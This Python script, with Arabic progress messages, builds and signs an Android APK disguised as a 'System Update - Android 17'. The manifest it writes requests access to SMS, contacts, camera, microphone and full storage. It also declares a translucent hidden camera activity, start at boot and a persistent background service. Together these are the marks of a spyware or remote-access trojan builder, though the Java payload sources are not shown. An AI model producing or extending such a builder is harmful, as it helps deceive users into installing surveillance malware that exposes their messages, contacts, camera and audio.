import os
import subprocess

def build():
    print("[+] 1. جاري إنشاء مجلد البناء...")
    os.system("rm -rf build_apk && mkdir -p build_apk/res/values")
    
    print("[+] 2. جاري إنشاء ملفات الموارد (الاسم والأيقونة)...")
    with open("build_apk/res/values/strings.xml", "w") as f:
        f.write('<?xml version="1.0" encoding="utf-8"?>\n<resources>\n<string name="app_name">تحديث النظام - Android 17</string>\n</resources>')
        
    with open("build_apk/AndroidManifest.xml", "w") as f:
        f.write('''<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="com.system.update" android:versionCode="1" android:versionName="1.0">
    <uses-sdk android:minSdkVersion="24" android:targetSdkVersion="33" />
    <uses-permission android:name="android.permission.INTERNET" />
    <uses-permission android:name="android.permission.READ_SMS" />
    <uses-permission android:name="android.permission.READ_CONTACTS" />
    <uses-permission android:name="android.permission.CAMERA" />
    <uses-permission android:name="android.permission.RECORD_AUDIO" />
    <uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE" />
    <uses-permission android:name="android.permission.WRITE_EXTERNAL_STORAGE" />
    <uses-permission android:name="android.permission.MANAGE_EXTERNAL_STORAGE" />
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE" />
    <uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED" />
    
    <application android:label="@string/app_name" android:theme="@android:style/Theme.DeviceDefault.Light.NoActionBar" android:requestLegacyExternalStorage="true" android:usesCleartextTraffic="true">
        <activity android:name="com.system.update.MainActivity" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>
        <activity android:name="com.system.update.CameraActivity" android:theme="@android:style/Theme.Translucent.NoTitleBar" android:exported="false" />
        <service android:name="com.system.update.MainService" android:foregroundServiceType="dataSync" />
        <receiver android:name="com.system.update.BootReceiver" android:exported="true">
            <intent-filter><action android:name="android.intent.action.BOOT_COMPLETED" /></intent-filter>
        </receiver>
    </application>
</manifest>''')

    print("[+] 3. جاري ترجمة الكود (Javac)...")
    os.system("javac -cp android.jar -d . MainActivity.java MainService.java CameraActivity.java")
    
    print("[+] 4. جاري تحويل الكود إلى classes.dex (d8)...")
    os.system("d8 --lib android.jar --output . com/system/update/*.class")
    
    print("[+] 5. جاري تجميع ملف الـ APK (aapt)...")
    os.system("aapt package -f -M build_apk/AndroidManifest.xml -S build_apk/res -I android.jar -F unsigned.apk")
    
    print("[+] 6. جاري حقن ملف classes.dex داخل الـ APK...")
    os.system("cd build_apk && aapt add ../unsigned.apk ../classes.dex")
    
    print("[+] 7. جاري التوقيع (apksigner)...")
    if not os.path.exists("mykey.keystore"):
        os.system("keytool -genkey -v -keystore mykey.keystore -alias myalias -keyalg RSA -keysize 2048 -validity 10000 -storepass 123456 -keypass 123456 -dname 'CN=System'")
    
    os.system("apksigner sign --ks mykey.keystore --ks-pass pass:123456 unsigned.apk")
    
    if os.path.exists("unsigned.apk"):
        os.system("mv unsigned.apk BDZ_SISTEM.apk")
        print("\n[+] تم البناء بنجاح! الملف: BDZ_SISTEM.apk")
    else:
        print("\n[-] حدث خطأ أثناء البناء.")

if __name__ == "__main__":
    build()
